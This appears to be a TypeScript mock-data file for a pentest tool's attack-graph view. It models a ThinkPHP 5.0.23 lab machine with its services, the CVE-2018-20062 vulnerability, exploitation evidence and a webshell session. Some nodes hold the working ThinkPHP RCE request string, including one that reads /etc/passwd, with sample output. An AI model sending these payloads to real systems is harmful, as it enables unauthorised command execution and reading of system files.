import type { GraphNode, GraphEdge } from '@/types'

export const mockGraphNodes: GraphNode[] = [
  {
    id: 'n-target',
    type: 'target',
    label: '目标主机',
    detail: {
      title: 'http://192.168.1.100:8080',
      description: 'ThinkPHP 靶机，Apache 服务器',
      riskLevel: 'critical'
    }
  },
  {
    id: 'n-service-http',
    type: 'service',
    label: 'HTTP:8080',
    detail: {
      title: 'HTTP 服务 (8080)',
      description: 'Apache/2.4.38 + PHP/7.2.24，运行 ThinkPHP 5.0.23',
      service: 'Apache/2.4',
      riskLevel: 'high'
    }
  },
  {
    id: 'n-service-db',
    type: 'service',
    label: 'MySQL:3306',
    detail: {
      title: 'MySQL 数据库 (3306)',
      description: 'MySQL 5.7，暴露于内网，未设防火墙规则',
      service: 'MySQL/5.7',
      riskLevel: 'medium'
    }
  },
  {
    id: 'n-vuln-rce',
    type: 'vulnerability',
    label: 'ThinkPHP RCE',
    detail: {
      title: 'CVE-2018-20062 — ThinkPHP 5.0.23 RCE',
      description: '路由解析缺陷导致任意方法调用，可直接执行系统命令',
      riskLevel: 'critical',
      service: 'HTTP:8080',
      remediation: '升级 ThinkPHP 到 5.0.24+ 或 5.1.x，并禁用调试模式'
    }
  },
  {
    id: 'n-exploit',
    type: 'exploit_action',
    label: 'RCE Exploit',
    detail: {
      title: 'ThinkPHP 5023 RCE Exploit',
      description: '通过 GET /?s=index/\\think\\app/invokefunction&function=system&vars[]=id 触发',
      requestContent:
        'GET /?s=index/\\think\\app/invokefunction&function=system&vars[]=id HTTP/1.1\nHost: 192.168.1.100:8080',
      responseExcerpt: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)',
      riskLevel: 'critical'
    }
  },
  {
    id: 'n-evidence',
    type: 'evidence',
    label: 'RCE 证据',
    detail: {
      title: '命令执行证据',
      description: '成功执行 id、whoami、cat /etc/passwd，确认任意命令执行权限',
      evidenceSummary: 'uid=33(www-data)；/etc/passwd 首行已读取',
      requestContent:
        'GET /?s=index/\\think\\app/invokefunction&function=system&vars[]=cat+/etc/passwd HTTP/1.1',
      responseExcerpt: 'root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin',
      riskLevel: 'critical'
    }
  },
  {
    id: 'n-session',
    type: 'session',
    label: 'Shell Session',
    detail: {
      title: 'Web Shell 会话',
      description: '通过 RCE 植入 webshell，获得持久化访问',
      riskLevel: 'critical',
      remediation: '立即删除 webshell，修复漏洞，检查入侵痕迹'
    }
  }
]

export const mockGraphEdges: GraphEdge[] = [
  {
    id: 'e-1',
    source: 'n-target',
    target: 'n-service-http',
    relation: 'exposes',
    label: 'exposes'
  },
  {
    id: 'e-2',
    source: 'n-target',
    target: 'n-service-db',
    relation: 'exposes',
    label: 'exposes'
  },
  {
    id: 'e-3',
    source: 'n-service-http',
    target: 'n-vuln-rce',
    relation: 'matched_with',
    label: 'matched_with'
  },
  {
    id: 'e-4',
    source: 'n-vuln-rce',
    target: 'n-exploit',
    relation: 'exploited_by',
    label: 'exploited_by'
  },
  {
    id: 'e-5',
    source: 'n-exploit',
    target: 'n-evidence',
    relation: 'verified_by',
    label: 'verified_by'
  },
  {
    id: 'e-6',
    source: 'n-exploit',
    target: 'n-session',
    relation: 'yields',
    label: 'yields'
  }
]
